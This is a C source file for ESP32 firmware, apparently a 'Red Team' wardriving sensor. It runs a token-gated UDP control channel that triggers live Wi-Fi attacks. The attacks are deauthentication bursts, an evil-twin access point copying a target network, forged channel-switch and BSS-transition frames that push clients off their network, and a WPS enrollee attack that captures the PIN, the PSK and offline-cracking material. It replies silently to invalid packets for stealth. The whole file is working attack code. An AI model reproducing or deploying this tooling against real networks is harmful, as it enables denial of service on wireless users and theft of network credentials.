/*
 * deauth_udp — Listener UDP de control para ráfagas deauth (opt-in Red Team).
 */

#include "deauth_udp.h"

#if CONFIG_WARDRIVE_DEAUTH_ENABLE

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "cJSON.h"
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "lwip/sockets.h"

#include "deauth_tx.h"
#include "evil_twin.h"
#include "session.h"
#include "wps_enrollee.h"

static const char *TAG = "DEAUTH_UDP";

#define CTRL_PORT        47472
#define RX_BUF_LEN       512
#define TOKEN_MAX        64

static bool parse_mac(const char *str, uint8_t out[6])
{
    if (str == NULL || strlen(str) != 17) {
        return false;
    }
    unsigned v[6];
    if (sscanf(str, "%2x:%2x:%2x:%2x:%2x:%2x", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5]) != 6) {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        out[i] = (uint8_t)v[i];
    }
    return true;
}

static void send_json(int sock, const struct sockaddr_in *dest, const char *json)
{
    sendto(sock, json, strlen(json), 0, (const struct sockaddr *)dest, sizeof(*dest));
}

static void udp_task(void *pv)
{
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        ESP_LOGE(TAG, "socket: errno %d", errno);
        vTaskDelete(NULL);
        return;
    }

    /* Aceptar datagramas BROADCAST: permite al cliente localizar el sensor con
     * un solo paquete a 255.255.255.255 en vez de recorrer 253 IPs (30 s frente
     * a <1 s). Sin esta opción lwIP descarta el broadcast aunque el socket esté
     * en INADDR_ANY. */
    int bc = 1;
    setsockopt(sock, SOL_SOCKET, SO_BROADCAST, &bc, sizeof(bc));

    struct sockaddr_in bind_addr = {0};
    bind_addr.sin_family = AF_INET;
    bind_addr.sin_port = htons(CTRL_PORT);
    bind_addr.sin_addr.s_addr = htonl(INADDR_ANY);
    if (bind(sock, (struct sockaddr *)&bind_addr, sizeof(bind_addr)) != 0) {
        ESP_LOGE(TAG, "bind :%u: errno %d", CTRL_PORT, errno);
        close(sock);
        vTaskDelete(NULL);
        return;
    }
    ESP_LOGW(TAG, "Control deauth ACTIVO en udp/%u (token requerido)", CTRL_PORT);

    /* ANUNCIO PERIÓDICO: el sensor publica su IP al broadcast del hotspot, así
     * el cliente lo localiza con UN paquete en vez de escanear 253 IPs (~30 s,
     * y fallaba cada vez que el reinicio cambiaba la IP). El anuncio no lleva
     * token: solo dice "existo y esta es mi IP", sin datos operativos. */
    int64_t ultimo_anuncio = 0;

    char rxb[RX_BUF_LEN];
    while (true) {
        struct sockaddr_in src = {0};
        socklen_t slen = sizeof(src);
        int n = recvfrom(sock, rxb, sizeof(rxb) - 1, 0, (struct sockaddr *)&src, &slen);
        if (n <= 0) {
            vTaskDelay(pdMS_TO_TICKS(100));
        } else {
            rxb[n] = '\0';
        }

        /* Aprovechar cada vuelta del bucle (haya o no datagrama) para anunciar. */
        {
            int64_t ahora = esp_timer_get_time();
            if (ahora - ultimo_anuncio > 5000000LL) {
                ultimo_anuncio = ahora;
                esp_netif_t *netif = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
                esp_netif_ip_info_t ipi = {0};
                if (netif != NULL &&
                    esp_netif_get_ip_info(netif, &ipi) == ESP_OK &&
                    ipi.ip.addr != 0) {
                    uint8_t mac[6] = {0};
                    esp_wifi_get_mac(WIFI_IF_STA, mac);
                    char adv[160];
                    snprintf(adv, sizeof(adv),
                             "{\"type\":\"sensor_announce\",\"ip\":\"" IPSTR "\","
                             "\"port\":%u,\"session\":\"%s\","
                             "\"mac\":\"%02X:%02X:%02X:%02X:%02X:%02X\"}",
                             IP2STR(&ipi.ip), CTRL_PORT, session_get_id(),
                             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
                    struct sockaddr_in bc_addr = {0};
                    bc_addr.sin_family = AF_INET;
                    bc_addr.sin_port = htons(CTRL_PORT);
                    bc_addr.sin_addr.s_addr = htonl(INADDR_BROADCAST);
                    sendto(sock, adv, strlen(adv), 0,
                           (struct sockaddr *)&bc_addr, sizeof(bc_addr));
                }
            }
        }

        if (n <= 0) {
            continue;
        }

        cJSON *root = cJSON_Parse(rxb);
        if (root == NULL) {
            continue; /* Payload inválido: sin respuesta (stealth). */
        }
        const char *cmd = cJSON_GetStringValue(cJSON_GetObjectItem(root, "cmd"));
        const char *token = cJSON_GetStringValue(cJSON_GetObjectItem(root, "token"));

        /* Gate de token: sin token válido no se responde NADA. */
        if (token == NULL || strlen(token) == 0 ||
            strlen(token) > TOKEN_MAX ||
            strcmp(token, CONFIG_WARDRIVE_DEAUTH_TOKEN) != 0) {
            cJSON_Delete(root);
            continue;
        }

        if (cmd != NULL && strcmp(cmd, "ping") == 0) {
            char resp[96];
            snprintf(resp, sizeof(resp), "{\"type\":\"pong\",\"session\":\"%s\"}", session_get_id());
            send_json(sock, &src, resp);
        } else if (cmd != NULL && strcmp(cmd, "deauth") == 0) {
            deauth_request_t req = {0};
            const char *bssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "bssid"));
            const char *sta_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "sta"));
            cJSON *ch_j = cJSON_GetObjectItem(root, "channel");
            cJSON *reason_j = cJSON_GetObjectItem(root, "reason");
            cJSON *count_j = cJSON_GetObjectItem(root, "count");

            bool ok = parse_mac(bssid_s, req.bssid);
            if (ok && sta_s != NULL) {
                parse_mac(sta_s, req.sta);
            } else if (ok) {
                memcpy(req.sta, (uint8_t[6]){0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF}, 6);
            }
            req.channel = (ch_j != NULL && cJSON_IsNumber(ch_j)) ? (uint8_t)ch_j->valueint : 0;
            req.reason = (reason_j != NULL && cJSON_IsNumber(reason_j)) ? (uint16_t)reason_j->valueint : 1;
            req.count = (count_j != NULL && cJSON_IsNumber(count_j)) ? (uint8_t)count_j->valueint : 1;

            if (!ok || req.channel < 1 || req.channel > 177 || req.count < 1) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_request\"}");
            } else {
                if (req.count > CONFIG_WARDRIVE_DEAUTH_MAX_BURST) {
                    req.count = CONFIG_WARDRIVE_DEAUTH_MAX_BURST;
                }
                if (req.count > DEAUTH_MAX_COUNT) {
                    req.count = DEAUTH_MAX_COUNT;
                }
                if (deauth_tx_enqueue(&req)) {
                    char resp[80];
                    snprintf(resp, sizeof(resp), "{\"type\":\"queued\",\"count\":%u}", req.count);
                    send_json(sock, &src, resp);
                } else {
                    send_json(sock, &src, "{\"type\":\"error\",\"error\":\"rate_limited_or_full\"}");
                }
            }
        } else if (cmd != NULL && strcmp(cmd, "deauth_result") == 0) {
            /* Resultado REAL de la última ráfaga: la ejecución es diferida
             * (task de escaneo), así que el operador consulta aquí en vez de
             * abrir el puerto serie, que reiniciaría el chip. */
            deauth_result_t r;
            if (!deauth_tx_last_result(&r)) {
                send_json(sock, &src, "{\"type\":\"deauth_result\",\"valid\":false}");
            } else {
                char resp[256];
                snprintf(resp, sizeof(resp),
                         "{\"type\":\"deauth_result\",\"valid\":true,\"seq\":%u,"
                         "\"frames\":%u,\"requested\":%u,\"err\":%d,"
                         "\"bssid\":\"%02X:%02X:%02X:%02X:%02X:%02X\","
                         "\"channel\":%u,\"reason\":%u}",
                         (unsigned)r.seq, (unsigned)r.frames,
                         (unsigned)r.requested, (int)r.last_err,
                         r.bssid[0], r.bssid[1], r.bssid[2],
                         r.bssid[3], r.bssid[4], r.bssid[5],
                         (unsigned)r.channel, (unsigned)r.reason);
                send_json(sock, &src, resp);
            }
        } else if (cmd != NULL && strcmp(cmd, "deauth_probe") == 0) {
            /* Sonda de tipos de trama: se ejecuta AQUÍ (la tarea UDP puede
             * llamar a esp_wifi_80211_tx entre ciclos) y devuelve qué tipos
             * acepta el driver. */
            deauth_probe_t p;
            deauth_tx_probe(&p);
            char resp[256];
            snprintf(resp, sizeof(resp),
                     "{\"type\":\"deauth_probe\",\"accepted\":%u,"
                     "\"deauth\":%d,\"assoc\":%d,\"auth\":%d,"
                     "\"action\":%d,\"beacon\":%d,\"data\":%d}",
                     (unsigned)p.accepted_mask,
                     (int)p.errs[0], (int)p.errs[1], (int)p.errs[2],
                     (int)p.errs[3], (int)p.errs[4], (int)p.errs[5]);
            send_json(sock, &src, resp);
        } else if (cmd != NULL && strcmp(cmd, "twin") == 0) {
            /* Señuelo SoftAP: {cmd:"twin", bssid, ssid, channel, duration}.
             * Levanta un AP con el SSID/BSSID objetivo. Se revierte solo. */
            twin_request_t req = {0};
            const char *bssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "bssid"));
            const char *ssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "ssid"));
            cJSON *ch_j = cJSON_GetObjectItem(root, "channel");
            cJSON *dur_j = cJSON_GetObjectItem(root, "duration");

            req.channel = (ch_j != NULL && cJSON_IsNumber(ch_j)) ? (uint8_t)ch_j->valueint : 0;
            req.duration_s = (dur_j != NULL && cJSON_IsNumber(dur_j))
                                 ? (uint16_t)dur_j->valueint : 0;
            size_t slen = (ssid_s != NULL) ? strlen(ssid_s) : 0;
            if (slen > 32) {
                slen = 32;
            }
            if (ssid_s != NULL) {
                memcpy(req.ssid, ssid_s, slen);
            }
            req.ssid[slen] = '\0';

            if (!parse_mac(bssid_s, req.bssid) || req.channel < 1 ||
                req.channel > 177 || slen == 0) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_request\"}");
            } else if (twin_enqueue(&req)) {
                char resp[96];
                snprintf(resp, sizeof(resp),
                         "{\"type\":\"twin_queued\",\"ssid\":\"%s\",\"channel\":%u}",
                         req.ssid, (unsigned)req.channel);
                send_json(sock, &src, resp);
            } else {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"queue_full\"}");
            }
        } else if (cmd != NULL && strcmp(cmd, "twin_status") == 0) {
            twin_status_t st;
            twin_get_status(&st);
            char resp[192];
            snprintf(resp, sizeof(resp),
                     "{\"type\":\"twin_status\",\"active\":%s,\"clients\":%u,"
                     "\"remaining_s\":%u,\"err\":%d}",
                     st.active ? "true" : "false", (unsigned)st.clients,
                     (unsigned)st.remaining_s, (int)st.last_err);
            send_json(sock, &src, resp);
        } else if (cmd != NULL && strcmp(cmd, "csa") == 0) {
            /* CSA (802.11h): {cmd:"csa", bssid, ssid, channel, new_channel, count}.
             * Beacon con IE 37: el driver lo acepta y no requiere PMF. */
            csa_request_t req = {0};
            const char *bssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "bssid"));
            const char *ssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "ssid"));
            cJSON *ch_j = cJSON_GetObjectItem(root, "channel");
            cJSON *nch_j = cJSON_GetObjectItem(root, "new_channel");
            cJSON *cnt_j = cJSON_GetObjectItem(root, "count");

            req.channel = (ch_j != NULL && cJSON_IsNumber(ch_j)) ? (uint8_t)ch_j->valueint : 0;
            req.new_channel = (nch_j != NULL && cJSON_IsNumber(nch_j))
                                  ? (uint8_t)nch_j->valueint : 0;
            req.count = (cnt_j != NULL && cJSON_IsNumber(cnt_j)) ? (uint8_t)cnt_j->valueint : 5;
            if (req.count > 16) {
                req.count = 16;
            }
            size_t slen = (ssid_s != NULL) ? strlen(ssid_s) : 0;
            if (slen > 32) {
                slen = 32;
            }
            if (ssid_s != NULL) {
                memcpy(req.ssid, ssid_s, slen);
            }
            req.ssid_len = (uint8_t)slen;

            if (!parse_mac(bssid_s, req.bssid) || req.channel < 1 ||
                req.channel > 177 || req.new_channel < 1 || req.new_channel > 177) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_request\"}");
            } else if (csa_tx_enqueue(&req)) {
                char resp[96];
                snprintf(resp, sizeof(resp),
                         "{\"type\":\"csa_queued\",\"count\":%u,\"new_channel\":%u}",
                         (unsigned)req.count, (unsigned)req.new_channel);
                send_json(sock, &src, resp);
            } else {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"queue_full\"}");
            }
        } else if (cmd != NULL && strcmp(cmd, "csa_result") == 0) {
            csa_result_t r;
            if (!csa_tx_last_result(&r)) {
                send_json(sock, &src, "{\"type\":\"csa_result\",\"valid\":false}");
            } else {
                char resp[180];
                snprintf(resp, sizeof(resp),
                         "{\"type\":\"csa_result\",\"valid\":true,\"seq\":%u,"
                         "\"frames\":%u,\"requested\":%u,\"err\":%d,"
                         "\"new_channel\":%u}",
                         (unsigned)r.seq, (unsigned)r.frames,
                         (unsigned)r.requested, (int)r.last_err,
                         (unsigned)r.new_channel);
                send_json(sock, &src, resp);
            }
        } else if (cmd != NULL && strcmp(cmd, "btm") == 0) {
            /* BTM (802.11v): {cmd:"btm", bssid, sta, cand, cand_channel, count}.
             * Action frame en vez de deauth: el blob del C5 la acepta
             * (verificado con deauth_probe). */
            btm_request_t req = {0};
            const char *bssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "bssid"));
            const char *sta_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "sta"));
            const char *cand_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "cand"));
            cJSON *ch_j = cJSON_GetObjectItem(root, "channel");
            cJSON *cch_j = cJSON_GetObjectItem(root, "cand_channel");
            cJSON *cnt_j = cJSON_GetObjectItem(root, "count");

            req.channel = (ch_j != NULL && cJSON_IsNumber(ch_j)) ? (uint8_t)ch_j->valueint : 0;
            req.cand_chan = (cch_j != NULL && cJSON_IsNumber(cch_j))
                                ? (uint8_t)cch_j->valueint : req.channel;
            req.count = (cnt_j != NULL && cJSON_IsNumber(cnt_j)) ? (uint8_t)cnt_j->valueint : 3;
            if (req.count > 8) {
                req.count = 8;
            }
            bool ok_btm = parse_mac(bssid_s, req.bssid) && parse_mac(cand_s, req.cand);
            if (sta_s != NULL && sta_s[0] != '\0') {
                ok_btm = parse_mac(sta_s, req.sta) && ok_btm;
            } else {
                memset(req.sta, 0xFF, 6);
            }
            if (!ok_btm || req.channel < 1 || req.channel > 177) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_request\"}");
            } else if (btm_tx_enqueue(&req)) {
                char resp[80];
                snprintf(resp, sizeof(resp), "{\"type\":\"btm_queued\",\"count\":%u}",
                         (unsigned)req.count);
                send_json(sock, &src, resp);
            } else {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"queue_full\"}");
            }
        } else if (cmd != NULL && strcmp(cmd, "btm_result") == 0) {
            btm_result_t r;
            if (!btm_tx_last_result(&r)) {
                send_json(sock, &src, "{\"type\":\"btm_result\",\"valid\":false}");
            } else {
                char resp[200];
                snprintf(resp, sizeof(resp),
                         "{\"type\":\"btm_result\",\"valid\":true,\"seq\":%u,"
                         "\"frames\":%u,\"requested\":%u,\"err\":%d,"
                         "\"sta\":\"%02X:%02X:%02X:%02X:%02X:%02X\"}",
                         (unsigned)r.seq, (unsigned)r.frames,
                         (unsigned)r.requested, (int)r.last_err,
                         r.sta[0], r.sta[1], r.sta[2],
                         r.sta[3], r.sta[4], r.sta[5]);
                send_json(sock, &src, resp);
            }
        } else if (cmd != NULL && strcmp(cmd, "wps") == 0) {
            /* Enrollee WPS: {cmd:"wps", bssid, ssid, channel}. */
            wps_capture_req_t req = {0};
            const char *bssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "bssid"));
            const char *ssid_s = cJSON_GetStringValue(cJSON_GetObjectItem(root, "ssid"));
            cJSON *ch_j = cJSON_GetObjectItem(root, "channel");

            bool ok = parse_mac(bssid_s, req.bssid);
            size_t slen = (ssid_s != NULL) ? strlen(ssid_s) : 0;
            if (slen > 32) {
                slen = 32;
            }
            if (ok && slen > 0) {
                memcpy(req.ssid, ssid_s, slen);
                req.ssid[slen] = '\0';
                req.ssid_len = (uint8_t)slen;
            } else {
                ok = false;
            }
            req.channel = (ch_j != NULL && cJSON_IsNumber(ch_j)) ? (uint8_t)ch_j->valueint : 0;

            if (!ok || req.channel < 1 || req.channel > 177) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_request\"}");
            } else if (wps_enrollee_request(&req)) {
                send_json(sock, &src, "{\"type\":\"wps_queued\"}");
            } else {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"busy_or_full\"}");
            }
        } else if (cmd != NULL && strcmp(cmd, "wps_finish") == 0) {
            /* {"cmd":"wps_finish","pin":"12345670"} — completa M3..M8 y saca la PSK. */
            const char *pin = cJSON_GetStringValue(cJSON_GetObjectItem(root, "pin"));
            if (pin == NULL || strlen(pin) != 8) {
                send_json(sock, &src, "{\"type\":\"error\",\"error\":\"bad_pin\"}");
            } else if (wps_enrollee_finish(pin)) {
                send_json(sock, &src, "{\"type\":\"wps_finish_queued\"}");
            } else {
                send_json(sock, &src, "{\"type\":\"error\","
                                      "\"error\":\"busy_or_no_material\"}");
            }
        } else if (cmd != NULL && strcmp(cmd, "wps_result") == 0) {
            const wps_capture_res_t *r = wps_enrollee_result();
            if (r == NULL) {
                send_json(sock, &src, "{\"type\":\"wps_result\",\"valid\":false}");
            } else {
                /* Hex del material necesario para derivar la AuthKey offline.
                 * Orden fijo (el cliente corta por longitudes conocidas):
                 *   sta_mac(6) nonce_e(16) nonce_r(16) pke(192) pkr(192)
                 *   dh_priv(192) ehash1(32) ehash2(32) = 678 B en total. */
                enum { HEX_BYTES = 6 + 16 + 16 + 192 + 192 + 192 + 32 + 32 };
                /* static: la tarea udp_task es única y este bloque no es
                 * reentrante. En pila (1357 B) desbordaba los 4096 de la tarea
                 * y corrompía el canary -> stack protection fault. */
                static char hex[HEX_BYTES * 2 + 1];
                static const char khex[] = "0123456789abcdef";
                size_t h = 0;

                #define HEXB(buf, n) do {                                    \
                    for (size_t _i = 0; _i < (size_t)(n); _i++) {            \
                        hex[h++] = khex[((buf)[_i] >> 4) & 0x0F];            \
                        hex[h++] = khex[(buf)[_i] & 0x0F];                   \
                    }                                                        \
                } while (0)

                HEXB(r->sta_mac, 6);
                HEXB(r->nonce_e, WPS_NONCE_LEN);
                HEXB(r->nonce_r, WPS_NONCE_LEN);
                HEXB(r->pke, WPS_PKEY_LEN);
                HEXB(r->pkr, WPS_PKEY_LEN);
                HEXB(r->pk_priv, WPS_PKEY_LEN);
                HEXB(r->ehash1, WPS_HASH_LEN);
                HEXB(r->ehash2, WPS_HASH_LEN);
                #undef HEXB
                hex[h] = '\0';

                char bssid[18] = {0};
                snprintf(bssid, sizeof(bssid), "%02X:%02X:%02X:%02X:%02X:%02X",
                         r->bssid[0], r->bssid[1], r->bssid[2],
                         r->bssid[3], r->bssid[4], r->bssid[5]);

                /* SSID escapado de forma mínima (sin comillas ni control). */
                char ssid_esc[WPS_SSID_MAX + 1];
                size_t si = 0;
                for (; si < sizeof(r->ssid) && r->ssid[si] != '\0' &&
                       si < sizeof(ssid_esc) - 1; si++) {
                    unsigned char c = r->ssid[si];
                    ssid_esc[si] = (c >= 0x20 && c != '"' && c != '\\') ? (char)c : '?';
                }
                ssid_esc[si] = '\0';

                /* Cabecera repetida en cada fragmento (corta: ~140 B). */
                char head[256];
                snprintf(head, sizeof(head),
                         "{\"type\":\"wps_material\",\"ok\":%s,\"status\":\"%s\","
                         "\"bssid\":\"%s\",\"ssid\":\"%s\","
                         "\"psk\":\"%s\",\"pin\":\"%s\",",
                         r->ok ? "true" : "false", r->status, bssid, ssid_esc,
                         r->creds.psk, r->creds.pin);

                /* Trozos de hex que caben en un datagrama sin fragmentación IP. */
                const size_t per = 1200;
                size_t hexlen = h;
                size_t nfrag = (hexlen + per - 1) / per;
                static char frame[1600];

                for (size_t f = 0; f < nfrag; f++) {
                    size_t off = f * per;
                    size_t take = (hexlen - off > per) ? per : (hexlen - off);
                    int n = snprintf(frame, sizeof(frame),
                                     "%s\"frag\":%u,\"of\":%u,\"hex\":\"%.*s\"}",
                                     head, (unsigned)f + 1, (unsigned)nfrag,
                                     (int)take, hex + off);
                    if (n <= 0 || (size_t)n >= sizeof(frame) ||
                        sendto(sock, frame, (size_t)n, 0,
                               (const struct sockaddr *)&src, sizeof(src)) < 0) {
                        ESP_LOGW(TAG, "Fragmento WPS %u/%u no enviado",
                                 (unsigned)f + 1, (unsigned)nfrag);
                        break;
                    }
                }
                wps_enrollee_result_consume();
            }
        }
        cJSON_Delete(root);
    }
}

esp_err_t deauth_udp_start(void)
{
    if (CONFIG_WARDRIVE_DEAUTH_TOKEN[0] == '\0') {
        ESP_LOGW(TAG, "WARDRIVE_DEAUTH_TOKEN vacío: canal de control INACTIVO");
        return ESP_ERR_INVALID_STATE;
    }
    deauth_tx_init();
    /* 4096 B desbordaba (canary corrupto en socket()); medido en hardware con
     * los buffers ya en static, el mayor bloque libre tras arrancar el sensor
     * es ~7680 B, así que 8192 no cabe. 6144 deja margen real. */
    ESP_LOGI(TAG, "heap antes de la tarea: libre=%u mayor_bloque=%u",
             (unsigned)esp_get_free_heap_size(),
             (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_8BIT));
    if (xTaskCreate(udp_task, "deauth_udp", 6144, NULL, 4, NULL) != pdPASS) {
        ESP_LOGE(TAG, "xTaskCreate deauth_udp(8192) falló: libre=%u mayor=%u",
                 (unsigned)esp_get_free_heap_size(),
                 (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_8BIT));
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}

#else /* !CONFIG_WARDRIVE_DEAUTH_ENABLE */

esp_err_t deauth_udp_start(void)
{
    return ESP_ERR_NOT_SUPPORTED;
}

#endif /* CONFIG_WARDRIVE_DEAUTH_ENABLE */
